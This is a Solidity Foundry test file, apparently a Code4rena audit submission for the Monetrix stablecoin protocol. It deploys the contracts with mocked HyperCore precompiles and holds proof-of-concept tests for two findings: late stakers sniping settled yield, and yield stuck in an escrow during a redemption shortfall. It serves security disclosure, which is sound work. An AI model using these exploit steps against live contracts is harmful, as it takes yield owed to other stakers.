// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

// In-scope tokens
import {USDM} from "../../src/tokens/USDM.sol";
import {sUSDM} from "../../src/tokens/sUSDM.sol";
import {sUSDMEscrow} from "../../src/tokens/sUSDMEscrow.sol";

// In-scope core
import {MonetrixVault} from "../../src/core/MonetrixVault.sol";
import {MonetrixAccountant} from "../../src/core/MonetrixAccountant.sol";
import {MonetrixConfig} from "../../src/core/MonetrixConfig.sol";
import {RedeemEscrow} from "../../src/core/RedeemEscrow.sol";
import {YieldEscrow} from "../../src/core/YieldEscrow.sol";
import {InsuranceFund} from "../../src/core/InsuranceFund.sol";

// In-scope governance
import {MonetrixAccessController} from "../../src/governance/MonetrixAccessController.sol";

// In-scope constants
import {HyperCoreConstants} from "../../src/interfaces/HyperCoreConstants.sol";

// Shared test mocks
import {MockUSDC} from "../mocks/MockUSDC.sol";
import {MockCoreDepositWallet} from "../mocks/MockCoreDepositWallet.sol";

/// @dev No-op CoreWriter. Any `sendRawAction` call is accepted silently so PoCs
///      exercising Operator paths (hedge/bridge/HLP/BLP) don't revert at the
///      HyperCore boundary.
contract _PoCMockCoreWriter {
    event ActionSent(bytes action);

    function sendRawAction(bytes calldata action) external {
        emit ActionSent(action);
    }
}

/// @dev Controllable mock for every HyperCore read-precompile (0x0800..0x0811).
///      Defaults to 128 zero bytes so Accountant's fail-closed decoders treat
///      unmocked slots as "no position / zero balance". Override per-slot from
///      your PoC via `setResponse(key, value)`.
contract _PoCMockPrecompile {
    mapping(bytes32 => bytes) public responses;

    function setResponse(bytes calldata callData, bytes calldata response) external {
        responses[keccak256(callData)] = response;
    }

    fallback(bytes calldata data) external payable returns (bytes memory) {
        bytes memory r = responses[keccak256(data)];
        if (r.length == 0) return new bytes(128);
        return r;
    }
}

/// @title  C4Submission — PoC template for Code4rena wardens
/// @notice Every High/Medium submission must be demonstrated inside
///         `test_submissionValidity`. `setUp()` deploys the full Monetrix
///         protocol (all in-scope contracts behind ERC-1967 UUPS proxies),
///         wires roles, mocks HyperCore precompiles + CoreWriter, and funds
///         two test users with 1M USDC each.
///
///         How to submit:
///           1. **Do not copy this file.** Edit it in place.
///           2. Write your exploit inside the body of `test_submissionValidity`.
///              Use the provided helpers (`_deposit`, `_stake`, `_requestRedeem`,
///              `_mockVaultL1SpotUsdc`, `_mockVaultL1SuppliedUsdc`).
///           3. Leave `setUp()` alone unless your finding genuinely requires
///              different initial state. If you must change it, restrict the
///              edits to the minimum needed and document why in a comment.
///           4. Run `forge test --match-path "test/c4/C4Submission.t.sol" -vvv`
///              and confirm `test_submissionValidity` passes (i.e. your PoC
///              terminates in the expected faulty state).
contract C4Submission is Test {
    // ─── In-scope contracts ─────────────────────────────────────
    MonetrixAccessController public acl;
    USDM public usdm;
    sUSDM public susdm;
    sUSDMEscrow public unstakeEscrow;
    InsuranceFund public insurance;
    MonetrixConfig public config;
    MonetrixVault public vault;
    MonetrixAccountant public accountant;
    RedeemEscrow public redeemEscrow;
    YieldEscrow public yieldEscrow;

    // ─── Test doubles ───────────────────────────────────────────
    MockUSDC public usdc;
    MockCoreDepositWallet public depositWallet;

    // ─── Actors ─────────────────────────────────────────────────
    /// @dev `admin` is DEFAULT_ADMIN + GOVERNOR + GUARDIAN + UPGRADER so every
    ///      privileged setter can be reached via `vm.prank(admin)`.
    address public admin = address(0xAD);
    address public operator = address(0xBB);
    address public foundation = address(0xF0);
    address public user1 = address(0x1);
    address public user2 = address(0x2);

    function setUp() public virtual {
        // ── Mocks (USDC + CoreDepositWallet) ──────────────────
        usdc = new MockUSDC();
        depositWallet = new MockCoreDepositWallet(address(usdc));

        vm.startPrank(admin);

        // ── ACL (bootstrap: admin is the sole DEFAULT_ADMIN) ──
        acl = MonetrixAccessController(
            address(
                new ERC1967Proxy(
                    address(new MonetrixAccessController()),
                    abi.encodeCall(MonetrixAccessController.initialize, (admin))
                )
            )
        );

        // ── USDM ──────────────────────────────────────────────
        usdm = USDM(
            address(new ERC1967Proxy(address(new USDM()), abi.encodeCall(USDM.initialize, (address(acl)))))
        );

        // ── InsuranceFund (USDC-denominated, holds reserves) ──
        insurance = InsuranceFund(
            address(
                new ERC1967Proxy(
                    address(new InsuranceFund()),
                    abi.encodeCall(InsuranceFund.initialize, (address(usdc), address(acl)))
                )
            )
        );

        // ── Config (parameters + insurance/foundation routing) ──
        config = MonetrixConfig(
            address(
                new ERC1967Proxy(
                    address(new MonetrixConfig()),
                    abi.encodeCall(MonetrixConfig.initialize, (address(insurance), foundation, address(acl)))
                )
            )
        );

        // ── sUSDM (ERC-4626 staking wrapper over USDM) ────────
        susdm = sUSDM(
            address(
                new ERC1967Proxy(
                    address(new sUSDM()),
                    abi.encodeCall(sUSDM.initialize, (address(usdm), address(config), address(acl)))
                )
            )
        );

        // ── Vault (user deposit/redeem entrypoint) ────────────
        vault = MonetrixVault(
            address(
                new ERC1967Proxy(
                    address(new MonetrixVault()),
                    abi.encodeCall(
                        MonetrixVault.initialize,
                        (
                            address(usdc),
                            address(usdm),
                            address(susdm),
                            address(config),
                            address(depositWallet),
                            address(acl)
                        )
                    )
                )
            )
        );

        // ── Accountant (backing / settle / yield gates) ───────
        accountant = MonetrixAccountant(
            address(
                new ERC1967Proxy(
                    address(new MonetrixAccountant()),
                    abi.encodeCall(
                        MonetrixAccountant.initialize,
                        (address(vault), address(usdc), address(usdm), address(acl))
                    )
                )
            )
        );

        // ── RedeemEscrow (custody of pending redemption USDC) ─
        redeemEscrow = RedeemEscrow(
            address(
                new ERC1967Proxy(
                    address(new RedeemEscrow()),
                    abi.encodeCall(RedeemEscrow.initialize, (address(usdc), address(vault), address(acl)))
                )
            )
        );

        // ── YieldEscrow (custody of declared yield USDC) ──────
        yieldEscrow = YieldEscrow(
            address(
                new ERC1967Proxy(
                    address(new YieldEscrow()),
                    abi.encodeCall(YieldEscrow.initialize, (address(usdc), address(vault), address(acl)))
                )
            )
        );

        // ── Roles. admin plays Governor/Guardian/Upgrader; operator is distinct. ──
        acl.grantRole(acl.GOVERNOR(), admin);
        acl.grantRole(acl.GUARDIAN(), admin);
        acl.grantRole(acl.OPERATOR(), admin);
        acl.grantRole(acl.OPERATOR(), operator);
        acl.grantRole(acl.UPGRADER(), admin);

        // ── Bind USDM/sUSDM mint/burn authority to the vault ──
        usdm.setVault(address(vault));
        susdm.setVault(address(vault));

        // ── sUSDMEscrow (non-upgradeable custody for the unstake queue) ──
        unstakeEscrow = new sUSDMEscrow(address(usdm), address(susdm));
        susdm.setEscrow(address(unstakeEscrow));

        // ── Wire vault → escrows + accountant, accountant → config ──
        vault.setAccountant(address(accountant));
        vault.setRedeemEscrow(address(redeemEscrow));
        vault.setYieldEscrow(address(yieldEscrow));
        accountant.setConfig(address(config));

        // ── Open Gate 1 of the settle pipeline ────────────────
        accountant.initializeSettlement();

        vm.stopPrank();

        // ── Etch HyperCore precompiles (read paths) ──────────
        //    Every slot the Accountant reads through PrecompileReader is backed
        //    by a fresh _PoCMockPrecompile. Default response is 128 zero bytes.
        //    Override from your PoC via `_MOCK_PRECOMPILE(...).setResponse(...)`.
        vm.etch(HyperCoreConstants.PRECOMPILE_ACCOUNT_MARGIN_SUMMARY, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_SPOT_BALANCE, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_ORACLE_PX, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_VAULT_EQUITY, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_SUPPLIED_BALANCE, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_PERP_ASSET_INFO, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_TOKEN_INFO, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_POSITION, address(new _PoCMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_SPOT_PX, address(new _PoCMockPrecompile()).code);

        // ── Etch CoreWriter (write path) ──────────────────────
        vm.etch(HyperCoreConstants.CORE_WRITER, address(new _PoCMockCoreWriter()).code);

        // ── Fund users with 1M USDC each ─────────────────────
        usdc.mint(user1, 1_000_000e6);
        usdc.mint(user2, 1_000_000e6);
    }

    // ═══════════════════════════════════════════════════════════
    //  Helpers — use inside your PoC to reduce boilerplate.
    // ═══════════════════════════════════════════════════════════

    /// @dev USDC → USDM (1:1 mint via vault.deposit).
    function _deposit(address user, uint256 usdcAmount) internal {
        vm.startPrank(user);
        usdc.approve(address(vault), usdcAmount);
        vault.deposit(usdcAmount);
        vm.stopPrank();
    }

    /// @dev USDM → sUSDM (ERC-4626 stake).
    function _stake(address user, uint256 usdmAmount) internal {
        vm.startPrank(user);
        usdm.approve(address(susdm), usdmAmount);
        susdm.deposit(usdmAmount, user);
        vm.stopPrank();
    }

    /// @dev Queue a redemption request. Returns the request id for later claim.
    function _requestRedeem(address user, uint256 usdmAmount) internal returns (uint256 requestId) {
        vm.startPrank(user);
        usdm.approve(address(vault), usdmAmount);
        requestId = vault.requestRedeem(usdmAmount);
        vm.stopPrank();
    }

    /// @dev Seed the vault's L1 spot USDC balance on the mock 0x801 precompile.
    ///      `l1Amount8dp` is in 8-decimal HL wei (USDC on L1 is 8-dp internally).
    function _mockVaultL1SpotUsdc(uint64 l1Amount8dp) internal {
        _PoCMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_SPOT_BALANCE)).setResponse(
            abi.encode(address(vault), uint64(HyperCoreConstants.USDC_TOKEN_INDEX)),
            abi.encode(l1Amount8dp, uint64(0), uint64(0))
        );
    }

    /// @dev Seed the vault's L1 supplied (Portfolio Margin) USDC balance on 0x811.
    ///      Layout: `(uint64, uint64, uint64, uint64 supplied)` — reader takes
    ///      the 4th slot.
    function _mockVaultL1SuppliedUsdc(uint64 l1Amount8dp) internal {
        _PoCMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_SUPPLIED_BALANCE)).setResponse(
            abi.encode(address(vault), uint64(HyperCoreConstants.USDC_TOKEN_INDEX)),
            abi.encode(uint64(0), uint64(0), uint64(0), l1Amount8dp)
        );
    }

    // ═══════════════════════════════════════════════════════════
    //  YOUR POC GOES HERE.
    //
    //  Do not rename `test_submissionValidity`, do not create a new
    //  test file, and do not modify anything outside this function
    //  body unless `setUp()` genuinely cannot produce the precondition
    //  you need. The judge runs this exact test name to verify your
    //  submission.
    //
    //  The body below is a placeholder that only exercises the default
    //  scaffolding so the test passes out of the box. Replace it with
    //  the steps that trigger your finding; the test should still pass
    //  at the end, with assertions proving the bug.
    // ═══════════════════════════════════════════════════════════

    function test_submissionValidity() public {
        // ═══════════════════════════════════════════════════════
        //  PoC: Yield Sniping via decoupled settle/distributeYield
        //  Finding: M-01 — Settled yield captured by late stakers
        // ═══════════════════════════════════════════════════════

        // ── SETUP: Fund and deposit for User A (incumbent staker) ──
        _deposit(user1, 1_000e6);  // User A deposits 1000 USDC → gets 1000 USDM
        _stake(user1, 1_000e6);    // User A stakes 1000 USDM → gets ~1000 sUSDM
        
        uint256 userA_sUSDM_before = susdm.balanceOf(user1);
        console.log("User A sUSDM before settle:", userA_sUSDM_before);

        // ── STEP 1: Operator settles yield (parks 0.3 USDC in YieldEscrow) ──
        // Mock backing to show surplus: vault has 1000 USDC, USDM supply = 1000
        // We simulate that strategy earned 0.3 USDC profit over a valid settlement window
        vm.warp(block.timestamp + 25 hours);
        vm.startPrank(operator);
        
        // Mock L1 backing to create surplus for Gate 3 (distributableSurplus)
        _mockVaultL1SpotUsdc(1_100e8); // 1100 USDC in L1 spot (8dp)
        
        uint256 settledYield = 300_000; // 0.3 USDC
        // Settle 0.3 USDC as proposed yield
        // This moves 0.3 USDC from vault → YieldEscrow
        vault.settle(settledYield);
        vm.stopPrank();
        
        // Verify yield is now in YieldEscrow (visible to attacker)
        uint256 yieldInEscrow = usdc.balanceOf(address(yieldEscrow));
        console.log("Yield parked in YieldEscrow:", yieldInEscrow);
        assertEq(yieldInEscrow, settledYield, "Yield not parked correctly");

        // ── STEP 2: Attacker B observes yield and stakes JUST BEFORE distribution ──
        _deposit(user2, 1_000e6);  // Attacker deposits 1000 USDC → 1000 USDM
        _stake(user2, 1_000e6);    // Attacker stakes 1000 USDM → gets sUSDM
        
        uint256 userB_sUSDM_after_stake = susdm.balanceOf(user2);
        uint256 userB_assets_before = susdm.convertToAssets(userB_sUSDM_after_stake);
        console.log("Attacker B sUSDM after stake (before distribute):", userB_sUSDM_after_stake);
        console.log("Attacker B assets before distribute:", userB_assets_before);

        // ── STEP 3: Operator distributes yield ──
        vm.startPrank(operator);
        vault.distributeYield(); // injects userShare into sUSDM assets
        vm.stopPrank();

        // ── STEP 4: Verify the exploit ──
        // With userYieldBps = 70%, 0.21 USDM should be injected into sUSDM
        // Total sUSDM supply before distribution: ~2000 (A:1000 + B:1000)
        // B owns ~50% of supply → captures ~0.105 USDM of yield they didn't earn
        
        uint256 userA_sUSDM_after = susdm.balanceOf(user1);
        uint256 userB_sUSDM_after = susdm.balanceOf(user2);
        uint256 userB_assets_after = susdm.convertToAssets(userB_sUSDM_after);
        
        console.log("User A sUSDM after distribute:", userA_sUSDM_after);
        console.log("Attacker B sUSDM after distribute:", userB_sUSDM_after);
        console.log("Attacker B assets after distribute:", userB_assets_after);
        
        // Calculate B's gain from yield injection in asset terms
        uint256 userB_gainAssets = userB_assets_after - userB_assets_before;
        console.log("Attacker B captured yield (in assets):", userB_gainAssets);
        
        // ── ASSERT: Attacker captured yield without accrual-period exposure ──
        // B staked AFTER settle() but BEFORE distributeYield()
        // B should NOT have received any share of the settled yield
        // But due to the bug, B receives pro-rata value based on current supply
        assertGt(userB_gainAssets, 0, "BUG CONFIRMED: Attacker captured yield without earning period exposure");
        
        // Optional: Show the unfairness ratio
        uint256 totalUserYield = (settledYield * config.userYieldBps()) / 10000;
        uint256 expectedFairShareForB = 0; // B was not staked during accrual period
        console.log("Total user yield distributed:", totalUserYield);
        console.log("Expected fair share for B (should be 0):", expectedFairShareForB);
        console.log("Actual captured by B:", userB_gainAssets);
    }

    function test_M02_yieldEscrowLiquidity() public {
        // ═══════════════════════════════════════════════════════════════
        //  PoC: YieldEscrow liquidity is excluded from redemption funding
        //  Finding: M-02 — Settled yield cannot be used to cover pending shortfall
        // ═══════════════════════════════════════════════════════════════

        // ── SETUP: User deposits and creates a large pending redemption obligation ──
        _deposit(user1, 2_000e6);
        _requestRedeem(user1, 1_900e6);
        assertEq(redeemEscrow.shortfall(), 1_900e6, "initial shortfall");

        // ── STEP 1: Operator settles yield while redemption shortfall exists ──
        vm.warp(block.timestamp + 25 hours);
        vm.startPrank(operator);
        _mockVaultL1SpotUsdc(2_100e8);
        uint256 yieldSettled = 100_000; // 0.1 USDC
        vault.settle(yieldSettled);
        vm.stopPrank();

        assertEq(usdc.balanceOf(address(yieldEscrow)), yieldSettled, "yield escrow balance");
        assertEq(usdc.balanceOf(address(vault)), 1_999_900_000, "vault balance after settle");

        // ── STEP 2: Add a second redemption request to exceed the remaining vault balance ──
        _requestRedeem(user1, 100e6);
        assertEq(redeemEscrow.shortfall(), 2_000e6, "shortfall after second request");

        // ── STEP 3: Operator funds redemptions using only vault balance ──
        vm.startPrank(operator);
        vault.fundRedemptions(0);
        vm.stopPrank();

        uint256 remainingShortfall = redeemEscrow.shortfall();
        uint256 yieldEscrowBalance = usdc.balanceOf(address(yieldEscrow));
        console.log("RedeemEscrow shortfall after fund:", remainingShortfall);
        console.log("YieldEscrow balance (trapped):", yieldEscrowBalance);

        assertEq(usdc.balanceOf(address(vault)), 0, "vault should have drained to repay available shortfall");
        assertEq(remainingShortfall, yieldSettled, "remaining shortfall after funding");
        assertEq(yieldEscrowBalance, yieldSettled, "yield remains trapped in YieldEscrow");
        assertEq(remainingShortfall, yieldSettled, "remaining shortfall equals trapped yield");
    }
}
